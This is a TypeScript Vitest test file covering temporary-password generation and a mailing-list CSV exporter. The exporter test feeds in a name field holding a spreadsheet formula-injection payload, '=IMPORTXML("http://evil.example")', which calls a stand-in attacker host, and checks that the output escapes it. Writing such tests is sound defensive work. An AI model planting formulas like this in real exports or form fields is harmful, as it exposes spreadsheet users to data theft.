import { describe, expect, it } from "vitest";
import { generateTemporaryPassword } from "@/lib/auth/temp-password";
import { formatMailingListCsv } from "@/lib/mailing-list-csv";

describe("generateTemporaryPassword", () => {
  it("generates readable 19-character high-entropy temporary passwords", () => {
    const a = generateTemporaryPassword();
    const b = generateTemporaryPassword();

    expect(a).toMatch(/^IEEE-[A-Z2-9]{4}-[A-Z2-9]{4}-[A-Z2-9]{4}$/);
    expect(b).toMatch(/^IEEE-[A-Z2-9]{4}-[A-Z2-9]{4}-[A-Z2-9]{4}$/);
    expect(a.length).toBe(19);
    expect(a).not.toBe(b);
  });
});

describe("formatMailingListCsv", () => {
  it("formats subscribers and neutralizes CSV formula injection", () => {
    const csv = formatMailingListCsv([
      {
        id: 1,
        email: "student@ncit.edu.np",
        name: '=IMPORTXML("http://evil.example")',
        source: "footer",
        createdAt: new Date("2026-12-06T00:00:00.000Z"),
      },
      {
        id: 2,
        email: "+plus@example.com",
        name: null,
        source: "website",
        createdAt: new Date("2026-12-06T01:00:00.000Z"),
      },
    ]);

    const lines = csv.split("\n");
    expect(lines).toHaveLength(3);
    expect(lines[0]).toBe("id,email,name,source,subscribedAt");
    expect(lines[1]).toContain(`"'=IMPORTXML(""http://evil.example"")"`);
    expect(lines[1]).toContain(`"student@ncit.edu.np"`);
    expect(lines[2]).toContain(`"'+plus@example.com",""`);
  });
});
